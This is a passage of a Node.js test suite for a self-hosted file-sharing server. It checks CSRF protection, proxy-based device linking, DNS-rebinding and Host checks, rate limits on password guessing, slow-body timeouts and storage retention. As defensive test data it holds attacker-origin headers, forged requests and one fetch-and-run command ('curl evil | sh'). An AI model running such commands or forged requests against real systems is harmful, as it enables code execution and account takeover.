    assert.equal(r.status, 206);
    r = await get({ Range: 'bytes=8-', 'If-Range': '"something-else"' });
    assert.equal(r.status, 200, 'If-Range mismatch sends the whole file');
    r = await get({ 'If-None-Match': etag });
    assert.equal(r.status, 304);
    const empty = (await s.req('PUT', '/api/file?name=e.txt', { headers: h, body: '' })).json;
    r = await s.req('GET', `/api/file/${empty.id}`, { headers: { ...h, Range: 'bytes=0-' } });
    assert.equal(r.status, 200);
    const t = await sendText(s, h, 'x'.repeat(100));
    r = await s.req('GET', `/api/items/${t.id}/text`, { headers: h });
    assert.equal(r.headers['x-content-type-options'], 'nosniff');
    assert.match(r.headers['content-security-policy'], /sandbox/);
    assert.equal((await s.req('GET', `/api/items/${t.id}/text`, { headers: { ...h, 'If-None-Match': r.headers.etag } })).status, 304);
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A7 proxies & linking

test('A7: behind a proxy that hides addresses nothing is linked and autopair refuses', async () => {
  const s = await startServer('proxy', 8791);
  try {
    const K = s.key;
    // A NAS proxy: every client looks the same. (1.42.1: a documentation address, never this PC's own: Hyper-V's Default
    // Switch took 172.17.0.1 here after a restart, and the server rightly took that for its own machine.)
    const P = from('198.51.100.7');
    await s.req('GET', '/api/me', { headers: app(K, 'workpc00001', 'Work PC', 'windows', P) });
    const phone = await openEvents(s.port, app(K, 'phone000001', 'Pixel', 'android', P));
    await phone.wait('hello');
    let r = await s.req('POST', '/api/autopair', { headers: { ...P, Host: 'beam.nas.lan', ...sameOrigin } });
    assert.equal(r.status, 403, 'no key for strangers');
    r = await s.req('GET', '/api/me', { headers: { ...cookie(K, 'laptopbrow1', { 'X-Beam-Platform': 'web' }), ...P } });
    assert.equal(r.json.you, 'laptopbrow1', 'browser not merged into the phone');
    await s.req('GET', '/api/me', { headers: app(K, 'desktop0001', 'Desktop', 'windows', P) });
    r = await s.req('GET', '/api/me', { headers: app(K, 'workpc00001', 'Work PC', 'windows', P) });
    assert.equal(r.json.you, 'workpc00001', 'a sleeping PC is not merged into another');
    await waitFor(() => /connect from the same address 198\.51\.100\.7.*BEAM_TRUSTED_PROXIES/.test(s.out));
    // An appending proxy: the left part of X-Forwarded-For is the client's own claim and is ignored
    const phone2 = await openEvents(s.port, app(K, 'phone000002', 'Pixel2', 'android', from('100.80.0.8')));
    await phone2.wait('hello');
    r = await s.req('POST', '/api/autopair', { headers: { ...from('100.80.0.8, 100.64.0.99'), ...sameOrigin } });
    assert.equal(r.status, 403);
    phone.close();
    phone2.close();
  } finally { await s.stop(); }
});

test('A7: BEAM_TRUSTED_PROXIES, Tailscale linking, v4/v6 of one machine, reinstall rule', async () => {
  const ts = await fakeTailscale({ peers: [{ name: 'phone', ips: ['100.64.20.20', 'fd7a:115c:a1e0::20'] }] });
  const s = await startServer('link', 8791, { env: { BEAM_TRUSTED_PROXIES: '172.17.0.0/16', BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    const K = s.key;
    // a second hop through a trusted Docker proxy: the address before it is the client
    const phoneProfile = { 'X-Beam-Profile': 'cdcdcdcdcdcdcdcd' }; // (audit S-2: a reinstall merge needs both apps' account)
    const phoneApp = await openEvents(s.port, app(K, 'phoneapp001', 'Pixel', 'android', { ...from('100.64.20.20, 172.17.0.1'), ...phoneProfile }));
    await phoneApp.wait('hello');
    await sleep(300);
    let r = await s.req('GET', '/api/me', { headers: { ...cookie(K, 'phonebrow01', { 'X-Beam-Platform': 'web' }), ...from('fd7a:115c:a1e0::20') } });
    assert.equal(r.json.you, 'phoneapp001', 'browser on the IPv6 address of the same machine is linked');
    // reinstall rule: GUI apps only, and a linked browser tab doesn't block it
    const tab = await openEvents(s.port, { ...cookie(K, 'phonebrow01', { 'X-Beam-Platform': 'web' }), ...from('fd7a:115c:a1e0::20') }, '/api/events?platform=web');
    await tab.wait('hello');
    phoneApp.close();
    await sleep(300);
    await s.req('GET', '/api/me', { headers: app(K, 'phoneapp002', 'Pixel', 'android', { ...from('100.64.20.20'), ...phoneProfile }) });
    r = await s.req('GET', '/api/devices', { headers: app(K, 'phoneapp002', 'Pixel', 'android', { ...from('100.64.20.20'), ...phoneProfile }) });
    assert.deepEqual(r.json.devices.filter(d => d.name === 'Pixel').map(d => d.id), ['phoneapp002'], 'old app merged despite the open tab');
    await s.req('GET', '/api/me', { headers: app(K, 'cli00000001', 'cli', 'cli', from('100.64.20.20')) });
    await s.req('GET', '/api/me', { headers: app(K, 'cli00000002', 'cli', 'cli', from('100.64.20.20')) });
    r = await s.req('GET', '/api/devices', { headers: app(K, 'phoneapp002') });
    assert.equal(r.json.devices.filter(d => d.platform === 'cli').length, 2, 'CLI devices are never merged by the reinstall rule');
    // two Windows accounts on one PC (different X-Beam-Profile) stay two devices; the same account reinstalled merges
    const pc = extra => app(K, extra.id, 'PC', 'windows', { ...from('100.64.30.30'), 'X-Beam-Profile': extra.profile });
    await s.req('GET', '/api/me', { headers: pc({ id: 'pcuserA0001', profile: 'aaaaaaaaaaaaaaaa' }) });
    await sleep(20);
    await s.req('GET', '/api/me', { headers: pc({ id: 'pcuserB0001', profile: 'bbbbbbbbbbbbbbbb' }) });
    r = await s.req('GET', '/api/devices', { headers: app(K, 'phoneapp002') });
    assert.deepEqual(r.json.devices.filter(d => d.name === 'PC').map(d => d.id).sort(), ['pcuserA0001', 'pcuserB0001'], 'another Windows account is not a reinstall');
    await sleep(20);
    await s.req('GET', '/api/me', { headers: pc({ id: 'pcuserA0002', profile: 'aaaaaaaaaaaaaaaa' }) });
    r = await s.req('GET', '/api/devices', { headers: app(K, 'phoneapp002') });
    assert.deepEqual(r.json.devices.filter(d => d.name === 'PC').map(d => d.id).sort(), ['pcuserA0002', 'pcuserB0001'], 'the same account reinstalled is merged');
    // a loopback request that claims another Host is not "this computer"
    await s.req('GET', '/api/me', { headers: app(K, 'hostapp0001', 'Host', 'windows') });
    r = await s.req('GET', '/api/me', { headers: { ...cookie(K, 'rebind00001', { 'X-Beam-Platform': 'web' }), Host: 'evil.example:8791' } });
    assert.equal(r.json.you, 'rebind00001');
    tab.close();
  } finally { await s.stop(); await ts.close(); }
});

// ---------------------------------------------------------------- A8 CSRF

test('A8: cookie-authenticated changes need same-origin proof; JSON endpoints need JSON', async () => {
  const s = await startServer('csrf', 8791);
  try {
    const K = s.key;
    const pw = await post(s, '/api/password', { password: 'long enough pw' }, app(K, 'csrfapp0001'));
    assert.equal(pw.status, 200);
    const login = await post(s, '/api/login', { secret: 'long enough pw' }, { ...sameOrigin, Cookie: 'beam_device_id=csrfbrow001' });
    const token = cookieValue(login);
    const evil = { Origin: 'https://evil.tail9876.ts.net', 'Sec-Fetch-Site': 'same-site' };
    const lr = (await post(s, '/api/login-requests', { name: 'Attacker' }, from('100.64.66.66'))).json;
    let r = await s.req('POST', '/api/login-requests/approve', { headers: { ...cookie(token, 'csrfbrow001'), ...evil, 'Content-Type': 'text/plain' }, body: JSON.stringify({ code: lr.code }) });
    assert.equal(r.status, 403);
    r = await s.req('POST', '/api/password', { headers: { ...cookie(token, 'csrfbrow001'), ...evil, 'Content-Type': 'text/plain' }, body: '{"password":"attacker-pass"}' });
    assert.equal(r.status, 403);
    r = await s.req('POST', '/api/text', { headers: { ...cookie(token, 'csrfbrow001'), ...evil, 'Content-Type': 'text/plain' }, body: 'curl evil | sh' });
    assert.equal(r.status, 403);
    // Beam's own page: Sec-Fetch-Site, or a matching Origin, or the X-Beam-Device-Id header
    r = await s.req('POST', '/api/text', { headers: { ...cookie(token, 'csrfbrow001'), ...sameOrigin, 'Content-Type': 'text/plain' }, body: 'hi' });
    assert.equal(r.status, 415, 'cookie requests must send JSON');
    r = await post(s, '/api/text', { text: 'hi' }, { ...cookie(token, 'csrfbrow001'), Origin: `http://127.0.0.1:${s.port}` });
    assert.equal(r.status, 201);
    r = await post(s, '/api/text', { text: 'hi' }, { ...cookie(token, 'csrfbrow001'), 'X-Beam-Device-Id': 'csrfbrow001' });
    assert.equal(r.status, 201);
    r = await s.req('POST', '/api/logout', { headers: { ...cookie(token, 'csrfbrow001'), ...evil } });
    assert.equal(r.status, 403);
    r = await s.req('POST', '/api/autopair', { headers: { ...evil } });
    assert.equal(r.status, 403);
    r = await post(s, '/api/login', { secret: 'long enough pw' }, { ...evil });
    assert.equal(r.status, 403);
    // (audit 2026-10-11 S-1) Behind tailscale serve (no port in the Host): another port of the same name (Beam Family's
    // :8443), or the other scheme, is another site's page; the same name and scheme are Beam's own.
    const served = { Cookie: `__Host-beam_key=${encodeURIComponent(token)}; beam_device_id=csrfbrow001`, Host: 'beam.tail9876.ts.net', 'X-Forwarded-Proto': 'https', 'Sec-Fetch-Site': 'same-site' };
    for (const origin of ['https://beam.tail9876.ts.net:8443', 'http://beam.tail9876.ts.net']) {
      r = await s.req('POST', '/api/file', { headers: { ...served, Origin: origin, 'Content-Type': 'text/plain', 'X-Beam-Filename': 'planted.txt' }, body: 'x' });
      assert.equal(r.status, 403, origin);
      r = await s.req('POST', '/api/security/sign-out-others', { headers: { ...served, Origin: origin } });
      assert.equal(r.status, 403, origin);
    }
    r = await post(s, '/api/text', { text: 'from the served page' }, { ...served, Origin: 'https://beam.tail9876.ts.net' });
    assert.equal(r.status, 201, 'the served page itself');
    // bearer requests are not affected
    r = await s.req('POST', '/api/text', { headers: { ...app(K, 'csrfapp0001'), ...evil, 'Content-Type': 'text/plain' }, body: 'from curl' });
    assert.equal(r.status, 201);
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A9 password limits

// Sends the headers now and the body when finish() is called.
function delayedPost(port, route, body, headers) {
  const data = Buffer.from(JSON.stringify(body));
  let r;
  const done = new Promise(resolve => {
    r = http.request({ host: '127.0.0.1', port, method: 'POST', path: route, agent: false, headers: { ...headers, 'Content-Type': 'application/json', 'Content-Length': data.length } }, res => { res.resume(); res.on('end', () => resolve(res.statusCode)); });
    r.on('error', () => resolve('error'));
    r.flushHeaders();
  });
  return { done, finish: () => r.end(data) };
}

test('A9: password guesses are limited even in parallel; bad keys are limited too', async () => {
  const s = await startServer('pw', 8791);
  try {
    const K = s.key;
    await post(s, '/api/password', { password: 'correct horse battery' }, app(K, 'pwapp000001'));
    const burst = Array.from({ length: 15 }, (_, i) => delayedPost(s.port, '/api/login', { secret: `guess-${i}` }, { ...from('100.64.5.5'), ...sameOrigin }));
    await sleep(300);
    const t0 = Date.now();
    const hello = (async () => { await sleep(50); const t = Date.now(); await s.req('GET', '/api/hello'); return Date.now() - t; })();
    burst.forEach(b => b.finish());
    const statuses = await Promise.all(burst.map(b => b.done));
    assert.equal(statuses.filter(x => x === 403).length, 5, `statuses: ${statuses}`);
    assert.equal(statuses.filter(x => x === 429).length, 10);
    assert.ok((await hello) < 1500, 'the server stays responsive');
    assert.ok(Date.now() - t0 < 10000);
    let r = await post(s, '/api/login', { secret: 'correct horse battery' }, { ...from('100.64.5.5'), ...sameOrigin });
    assert.equal(r.status, 429, 'the address stays locked, even for the right password');
    // 30 attempts overall in 10 minutes
    let last;
    for (let i = 0; i < 31; i++) last = await post(s, '/api/login', { secret: `x${i}` }, { ...from(`100.64.6.${i}`), ...sameOrigin });
    assert.equal(last.status, 429);
    // bad bearer keys: 30 per address, then 429 for that address only
    for (let i = 0; i < 30; i++) await s.req('GET', '/api/me', { headers: { Authorization: `Bearer nope${i}`, ...from('100.64.7.7') } });
    r = await s.req('GET', '/api/me', { headers: { Authorization: `Bearer ${K}`, ...from('100.64.7.7') } });
    assert.equal(r.status, 429);
    r = await s.req('GET', '/api/me', { headers: { Authorization: `Bearer ${K}`, ...from('100.64.7.8') } });
    assert.equal(r.status, 200);
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A10 timeouts & connection caps

test('A10: slow unauthenticated bodies are cut off; too many from one address are refused', async () => {
  const s = await startServer('slow', 8791);
  try {
    const sockets = [];
    const closedAfter = new Promise(resolve => {
      const sock = require('node:net').connect(s.port, '127.0.0.1');
      const t = Date.now();
      sock.on('close', () => resolve(Date.now() - t));
      sock.on('error', () => {});
      sock.write('POST /api/login HTTP/1.1\r\nHost: x\r\nContent-Type: application/json\r\nContent-Length: 1000\r\n\r\n{"secret":"');
      sockets.push(sock);
    });
    const ms = await Promise.race([closedAfter, sleep(8000).then(() => Infinity)]);
    assert.ok(ms < 8000, 'a stalled body is dropped (after 30 s normally)');
    const held = Array.from({ length: 25 }, () => delayedPost(s.port, '/api/login-requests', { name: 'x' }, from('100.64.8.8')));
    await sleep(500);
    const quick = await post(s, '/api/login-requests', { name: 'y' }, from('100.64.8.8'));
    assert.equal(quick.status, 429);
    held.forEach(h => h.finish());
    await Promise.all(held.map(h => h.done));
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A11 login requests

test('A11: pending sign-in requests are capped; a device that signs in otherwise withdraws its own', async () => {
  const s = await startServer('lr', 8791);
  try {
    const K = s.key;
    const watcher = await openEvents(s.port, app(K, 'watcher0001', 'Watcher'));
    const mk = (ip, extra = {}) => post(s, '/api/login-requests', { name: 'New', ...extra }, from(ip));
    const a = await mk('100.64.3.1');
    await mk('100.64.3.1');
    await mk('100.64.3.1');
    assert.equal((await mk('100.64.3.1')).status, 429, '3 pending per address');
    await s.req('DELETE', `/api/login-requests/${a.json.id}`, { headers: { 'X-Beam-Login-Secret': a.json.secret } });
    assert.equal((await mk('100.64.3.1')).status, 201, 'settled requests do not count');
    for (let i = 0; i < 9; i++) for (let j = 0; j < 3; j++) await mk(`100.64.4.${i}`);
    assert.equal((await mk('100.64.5.1')).status, 429, '30 pending overall');
    const own = await mk('100.64.5.2', { deviceId: 'newdevice01' });
    assert.equal(own.status, 429);
    const s2 = await startServer('lr2', 8792);
    try {
      const r = await post(s2, '/api/login-requests', { name: 'Mine', deviceId: 'newdevice01' }, from('100.64.5.2'));
      const ev = await openEvents(s2.port, app(s2.key, 'watcher0002'));
      const listed = await s2.req('GET', '/api/login-requests', { headers: app(s2.key, 'watcher0002') });
      assert.equal(listed.json.requests[0].deviceId, 'newdevice01');
      await post(s2, '/api/password', { password: 'another password' }, app(s2.key, 'watcher0002'));
      const pw = await post(s2, '/api/login', { secret: 'another password', client: 'app', deviceId: 'newdevice01' }, from('100.64.5.2'));
      assert.equal(pw.status, 200);
      const poll = await s2.req('GET', `/api/login-requests/${r.json.id}`, { headers: { 'X-Beam-Login-Secret': r.json.secret } });
      assert.equal(poll.json.status, 'withdrawn');
      await ev.wait('login-request-done', d => d.id === r.json.id && d.status === 'withdrawn');
      ev.close();
    } finally { await s2.stop(); }
    watcher.close();
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- 1.7.2: the consolidated audit's fixes

test('1.7.2: automatic sign-in needs a Tailscale identity tailscaled confirms and this Beam’s own address; a set password changes only with the current one from such a sign-in; an outdated Windows app hears of the update at once', async () => {
  const ts = await fakeTailscale({ whois: { '100.64.60.1': { login: 'alice@example.com', node: 'alice-laptop' } } });
  const s = await startServer('audit172', 8791, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket } });
  try {
    // tailscaled has no answer for that address: no sign-in (it used to count as yes; here it would even own a new Beam)
    let r = await post(s, '/api/autopair', { client: 'app', name: 'Unknown' }, viaServe('100.64.60.9', 'alice@example.com'));
    assert.deepEqual([r.status, r.json.reason], [403, 'whois-unavailable'], r.body);
    // another name pointed at this server (what a page on another site does): no automatic sign-in
    r = await post(s, '/api/autopair', { client: 'app', name: 'Elsewhere' }, viaServe('100.64.60.1', 'alice@example.com', { Host: 'evil.example.com', 'X-Forwarded-Host': 'evil.example.com' }));
    assert.deepEqual([r.status, r.json.reason], [403, 'host'], r.body);
    assert.match(s.out, /Refused an automatic sign-in at an address that isn't this Beam's \(evil\.example\.com\)/);
    // its own name, confirmed: signed in (the first account on a new Beam owns it; 1.25: that first device is trusted)
    r = await post(s, '/api/autopair', { client: 'app', platform: 'web', name: 'Alice browser' }, viaServe('100.64.60.1', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    // (another automatic sign-in isn't)
    r = await post(s, '/api/autopair', { client: 'app', platform: 'web', name: 'Alice other browser' }, viaServe('100.64.60.1', 'alice@example.com'));
    assert.equal(r.status, 200, r.body);
    const ambient = { Authorization: `Bearer ${r.json.key}` };
    // a password set with the master key (a deliberate sign-in); from the Tailscale sign-in it changes only with it
    assert.equal((await post(s, '/api/password', { password: 'first password' }, { Authorization: `Bearer ${s.key}` })).status, 200);
    r = await post(s, '/api/password', { password: 'taken over' }, ambient);
    assert.deepEqual([r.status, r.json.reason], [403, 'current-password'], r.body);
    r = await post(s, '/api/password', { password: 'taken over', current: 'a wrong guess' }, ambient);
    assert.deepEqual([r.status, r.json.reason], [403, 'current-password'], r.body);
    r = await post(s, '/api/password', { password: 'second password', current: 'first password' }, ambient);
    assert.equal(r.status, 200, r.body);
    // a device id that is an Object.prototype name is no device id
    r = await s.req('GET', '/api/me', { headers: { Authorization: `Bearer ${s.key}`, 'X-Beam-Device-Id': '__proto__' } });
    assert.notEqual(r.json?.you, '__proto__');
    // a Windows app older than the build in dist hears of it as soon as it connects (not hours later)
    fs.writeFileSync(path.join(s.dist, 'Beam.exe'), 'not really an app');
    fs.writeFileSync(path.join(s.dist, 'Beam.exe.json'), JSON.stringify({ version: '9.9.9' }));
    const old = await openEvents(s.port, app(s.key, 'oldwinpc001', 'Old PC', 'windows', { 'X-Beam-App-Version': '1.7.1' }));
    const offer = await old.wait('app-update', d => d.windows?.version === '9.9.9', 5000);
    assert.equal(offer.data.windows.version, '9.9.9');
    old.close?.();
  } finally { await s.stop(); await ts.close(); }
});

// ---------------------------------------------------------------- A12/A13 streams & big texts

test('A12: a stream that stops reading is dropped once 1 MB is queued', async () => {
  const s = await startServer('stall', 8791);
  try {
    const K = s.key;
    const ev = await openEvents(s.port, app(K, 'stalled0001', 'Stalled', 'android'));
    await ev.wait('hello');
    ev.res.pause();
    const h = app(K, 'sender00001');
    // How much a stalled stream swallows before Beam's own queue grows depends on the system's socket buffers (about
    // 1.4 MB here, tens of MB in some containers): send until the server drops it, within a time limit.
    const until = Date.now() + 90_000;
    for (let i = 0; !/Dropped a stalled event stream/.test(s.out); i++) {
      assert.ok(Date.now() < until, 'the stalled stream was never dropped');
      await sendText(s, h, 'x'.repeat(16000) + i);
    }
  } finally { await s.stop(); }
});

test('A13: long texts live in data/texts, lists carry a 16 KB preview; old inline texts are moved out', async () => {
  let s = await startServer('texts', 8791);
  const h = app(s.key, 'textdev0001');
  try {
    const text = 'é'.repeat(100_000);
    const item = await sendText(s, h, text);
    assert.equal(item.truncated, true);
    assert.equal(item.textLength, 100_000);
    assert.equal(item.text.length, 16 * 1024);
    assert.ok(fs.existsSync(path.join(s.data, 'texts', `${item.id}.txt`)));
    assert.equal((await s.req('GET', `/api/items/${item.id}/text`, { headers: h })).body, text);
    assert.equal((await s.req('GET', `/api/items/${item.id}`, { headers: h })).json.text, text);
    const list = await s.req('GET', '/api/items', { headers: h });
    assert.equal(list.json.items[0].text.length, 16 * 1024);
    await sleep(200);
    assert.ok(fs.statSync(path.join(s.data, 'items.json')).size < 40_000);
  } finally { await s.stop(); }
  const file = path.join(s.data, 'items.json');
  const items = JSON.parse(fs.readFileSync(file, 'utf8'));
  items.push({ id: 'aaaaaaaaaaaaaaaa', kind: 'text', text: 'y'.repeat(200_000), from: null, device: 'Old', to: [], delivered: {}, ts: Date.now() - 1000 });
  fs.writeFileSync(file, JSON.stringify(items));
  s = await startServer('texts', 8791, { keep: true });
  try {
    assert.equal((await s.req('GET', '/api/items/aaaaaaaaaaaaaaaa/text', { headers: h })).body.length, 200_000);
    assert.ok(fs.existsSync(path.join(s.data, 'texts', 'aaaaaaaaaaaaaaaa.txt')));
    assert.match(s.out, /Moved 1 long text/);
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A14/A15 storage & retention

test('A14: BEAM_MAX_STORAGE_GB evicts delivered items, else answers 507', async () => {
  const s = await startServer('quota', 8791, { env: { BEAM_MAX_STORAGE_GB: String(2.5 / 1024) } }); // 2.5 MB
  try {
    const K = s.key;
    const a = app(K, 'quotaaaa001', 'A');
    const b = app(K, 'quotabbb001', 'B', 'android');
    await s.req('GET', '/api/me', { headers: b });
    const first = await upload(s, a, 'one.bin', crypto.randomBytes(1_500_000), { to: ['quotabbb001'] });
    let r = await post(s, '/api/uploads', { name: 'two.bin', size: 1_500_000 }, a);
    assert.equal(r.status, 507, 'nothing delivered yet, so nothing can go');
    assert.match(r.json.error, /storage limit/);
    await s.req('POST', `/api/items/${first.id}/ack`, { headers: b });
    r = await post(s, '/api/uploads', { name: 'two.bin', size: 1_500_000 }, a);
    assert.equal(r.status, 201, 'the delivered item made room');
    assert.equal((await s.req('GET', `/api/items/${first.id}`, { headers: a })).status, 404);
  } finally { await s.stop(); }
});

test('A15: retention keeps pinned items and gives undelivered ones longer; max items prefers delivered', async () => {
  const dir = path.join(TMP, 'retention', 'data');
  fs.rmSync(path.join(TMP, 'retention'), { recursive: true, force: true });
  fs.mkdirSync(dir, { recursive: true });
  const day = 86400e3;
  const mk = (id, ageDays, extra = {}) => ({ id, kind: 'text', text: id, from: 'aaaaaaaa01', device: 'A', to: ['bbbbbbbb01'], delivered: {}, ts: Date.now() - ageDays * day, ...extra });
  fs.writeFileSync(path.join(dir, 'devices.json'), JSON.stringify({ aaaaaaaa01: { id: 'aaaaaaaa01', name: 'A', platform: 'windows', firstSeen: 1, lastSeen: Date.now() }, bbbbbbbb01: { id: 'bbbbbbbb01', name: 'B', platform: 'android', firstSeen: 1, lastSeen: Date.now() } }));
  fs.writeFileSync(path.join(dir, 'items.json'), JSON.stringify([
    mk('0000000000000001', 100, { pinned: true }),
    mk('0000000000000002', 20, { delivered: { bbbbbbbb01: 1 } }),
    mk('0000000000000003', 20),
    mk('0000000000000004', 50),
    mk('0000000000000005', 1),
    mk('0000000000000006', 2, { delivered: { bbbbbbbb01: 1 } }),
  ]));
  const s = await startServer('retention', 8791, { keep: true });
  try {
    const h = app(s.key, 'aaaaaaaa01', 'A');
    let ids = (await s.req('GET', '/api/items', { headers: h })).json.items.map(i => i.id).sort();
    assert.deepEqual(ids, ['0000000000000001', '0000000000000003', '0000000000000005', '0000000000000006']);
    const r = await s.req('PATCH', '/api/settings', { headers: json(h), body: JSON.stringify({ maxItems: 3 }) });
    assert.equal(r.status, 200);
    await sleep(300);
    ids = (await s.req('GET', '/api/items', { headers: h })).json.items.map(i => i.id).sort();
    assert.deepEqual(ids, ['0000000000000001', '0000000000000003', '0000000000000005'], 'the delivered item went first');
  } finally { await s.stop(); }
});

// ---------------------------------------------------------------- A16/A17/A18/A19 startup, banner, logs, info

test('A16: BEAM_REQUIRE_DATA refuses an empty data folder; a lost key is reported loudly', async () => {
  const s = await startServer('require', 8791, { env: { BEAM_REQUIRE_DATA: '1' }, expectExit: true });
  assert.equal(await s.exited, 78);
  assert.match(s.out, /BEAM_REQUIRE_DATA=1/);
  const t = await startServer('lostkey', 8791);
  await t.stop();
  fs.rmSync(path.join(t.data, 'key'));
  fs.writeFileSync(path.join(t.data, 'items.json'), '[]');
  const u = await startServer('lostkey', 8791, { keep: true });
  await u.stop();
  assert.match(u.out, /Created a NEW Beam key .* already holds Beam data/);
});

test('A17/A18/A19: banner hides the key, pair command, logs, hello and info', async () => {
  const s = await startServer('ops', 8791);
  try {
    const K = s.key;
    assert.ok(!s.out.includes(K), 'the key is never printed');
    await waitFor(() => /server\.js" pair/.test(s.out)); // the banner follows the "is running" line
    const pair = await runNode(['pair'], serverEnv(8791, s.dir));
    assert.equal(pair.code, 0, pair.out);
    const link = /(http:\/\/\S+\/\?key=(bp_[\w-]+))/.exec(pair.out);
    assert.ok(link, pair.out);
    let r = await s.req('GET', `/?key=${link[2]}`);
    assert.equal(r.status, 302);
    assert.ok(cookieValue(r).startsWith('bt_'));
    r = await s.req('GET', `/?key=${link[2]}`);
    assert.equal(r.status, 200, 'a pairing link works once');
    const hello = (await s.req('GET', '/api/hello')).json;
    assert.equal(hello.api, 3);
    assert.equal(hello.urls, undefined, '(1.7.7, S-33) the addresses only for signed-in callers');
    const info = (await s.req('GET', '/api/info', { headers: app(K, 'opsdev00001') })).json;
    assert.ok(Array.isArray(info.urls));
    for (const f of ['tokens', 'move', 'export', 'read-markers', 'thumbnails']) assert.ok(info.features.includes(f));
    assert.ok(info.storage && info.uptime >= 0 && info.settings);
    const logs = (await s.req('GET', '/api/logs?lines=50', { headers: app(K, 'opsdev00001') })).json.lines;
    assert.ok(logs.some(l => /Signed in/.test(l)));
    // (1.7.3, S-19) a link signs in only with a pairing key: not with the master key or a device's own sign-in
    r = await s.req('GET', `/?key=${K}`);
    assert.ok(r.status === 200 && !cookieValue(r), 'not with the master key');
    const minted = cookieValue(await post(s, '/api/login', { secret: K }));
    assert.ok(minted?.startsWith('bt_'), 'the sign-in page takes it');
    r = await s.req('GET', `/?key=${minted}`);
    assert.ok(r.status === 200 && !cookieValue(r), 'not with a device’s sign-in');
    await waitFor(() => /A link with a lasting sign-in \(not a pairing key\) was opened/.test(fs.readFileSync(path.join(s.data, 'logs', 'server.log'), 'utf8')));
    const file = fs.readFileSync(path.join(s.data, 'logs', 'server.log'), 'utf8');
    assert.ok(!file.includes(K) && !file.includes(minted), 'no secrets in the log');
  } finally { await s.stop(); }
});

test('A20: --supervise restarts a crashed server and `stop` ends it cleanly', async () => {
  const s = await startServer('supervise', 8791, { args: ['--supervise'] });
  try {
    const pid1 = Number(fs.readFileSync(path.join(s.data, 'server.pid'), 'utf8'));
    // a crash: SIGKILL (SIGTERM, process.kill's default, is a clean stop on Linux, which the supervisor rightly lets go)
    process.kill(pid1, 'SIGKILL');
    await waitFor(async () => {
      try { const pid = Number(fs.readFileSync(path.join(s.data, 'server.pid'), 'utf8')); return pid !== pid1 && (await s.req('GET', '/api/hello')).status === 200; } catch { return false; }
    }, 10000);
    assert.match(fs.readFileSync(path.join(s.data, 'logs', 'supervisor.log'), 'utf8'), /restarting in/);
    const stop = await runNode(['stop'], serverEnv(8791, s.dir));
    assert.equal(stop.code, 0, stop.out);
    assert.equal(await Promise.race([s.exited, sleep(8000).then(() => 'still running')]), 0);
  } finally { await s.stop(); }
});

test('1.27.2: Beam says when it was down (a heartbeat; nothing after a clean stop or a short gap), and doesn’t start while an import writes its data folder', async () => {
  const alive = s => path.join(s.data, 'alive.json');
  const downAlerts = s => { try { return JSON.parse(fs.readFileSync(path.join(s.data, 'alerts.json'), 'utf8')).filter(a => a.kind === 'down'); } catch { return []; } };
  const stopClean = async s => { const r = await runNode(['stop'], serverEnv(8791, s.dir)); assert.equal(r.code, 0, r.out); await s.exited; };
  let s = await startServer('down', 8791);
  try {
    await waitFor(() => fs.existsSync(alive(s)));
    const beat = JSON.parse(fs.readFileSync(alive(s), 'utf8'));
    assert.ok(Number.isFinite(beat.at) && beat.node === process.version && !beat.stopped, JSON.stringify(beat));
    await stopClean(s);
    assert.equal(JSON.parse(fs.readFileSync(alive(s), 'utf8')).stopped, true, 'a clean stop marks it');
    // Down 15 minutes while Node.js changed (as on 2026-10-28: ESET updated it and its installer closed Beam)
    fs.writeFileSync(alive(s), JSON.stringify({ at: Date.now() - 15 * 60_000, version: '1.27.1', node: 'v24.0.0' }));
    s = await startServer('down', 8791, { keep: true });
    await waitFor(() => downAlerts(s).length === 1, 5000);
    const [a] = downAlerts(s);
    assert.equal(a.level, 'warn');
    assert.match(a.text, /^Beam was down for 15 minutes \(from about .+ to .+\): Node\.js was updated meanwhile \(v24\.0\.0 → v\d/);
    // A minute (a crash its supervisor restarted): nothing
    await stopClean(s);
    fs.writeFileSync(alive(s), JSON.stringify({ at: Date.now() - 60_000, version: '1.27.2', node: process.version }));
    s = await startServer('down', 8791, { keep: true });
    await sleep(1000);
    assert.equal(downAlerts(s).length, 1, 'a minute: no alert');
    // Ten minutes, the same Node.js: the computer restarted, or something closed it
    await stopClean(s);
    fs.writeFileSync(alive(s), JSON.stringify({ at: Date.now() - 10 * 60_000, version: '1.27.2', node: process.version }));
    s = await startServer('down', 8791, { keep: true });
    await waitFor(() => downAlerts(s).length === 2, 5000);
    assert.match(downAlerts(s)[0].text, /^Beam was down for 10 minutes .*: (the computer restarted|something closed it)/);
    // An import writing the data folder: Beam doesn't start (exit 0, so its supervisor and task just try later)
    await stopClean(s);
    fs.writeFileSync(path.join(s.data, 'importing'), JSON.stringify({ pid: process.pid, at: Date.now() }));
    const held = await startServer('down', 8791, { keep: true, expectExit: true });
    assert.equal(await Promise.race([held.exited, sleep(8000).then(() => 'still running')]), 0);
    assert.match(fs.readFileSync(path.join(s.data, 'logs', 'server.log'), 'utf8'), /An import is writing .*: Beam starts once it's done/);
    // A marker whose process is gone (an import that crashed) is removed, and Beam starts
    const gone = spawn(process.execPath, ['-e', ''], { stdio: 'ignore' });
    await new Promise(resolve => gone.once('exit', resolve));
    fs.writeFileSync(path.join(s.data, 'importing'), JSON.stringify({ pid: gone.pid, at: Date.now() }));
    s = await startServer('down', 8791, { keep: true });
    assert.ok(!fs.existsSync(path.join(s.data, 'importing')), 'the stale marker is gone');
  } finally { await s.stop(); }
});

test('A22: app builds: sidecars are read without side effects; a recreated dist/ is still watched', async () => {
  const s = await startServer('dist', 8791);
  try {
    const K = s.key;
    const ev = await openEvents(s.port, app(K, 'distdev0001', 'D', 'android'));
    fs.writeFileSync(path.join(s.dist, 'beam.apk'), 'PK');
    fs.writeFileSync(path.join(s.dist, 'beam.apk.json'), '{"version": "1.');
    await sleep(3500);
    assert.ok(fs.existsSync(path.join(s.dist, 'beam.apk.json')), 'half-written sidecar left alone');
    fs.rmSync(s.dist, { recursive: true, force: true });
    await sleep(500);
    fs.mkdirSync(s.dist, { recursive: true });
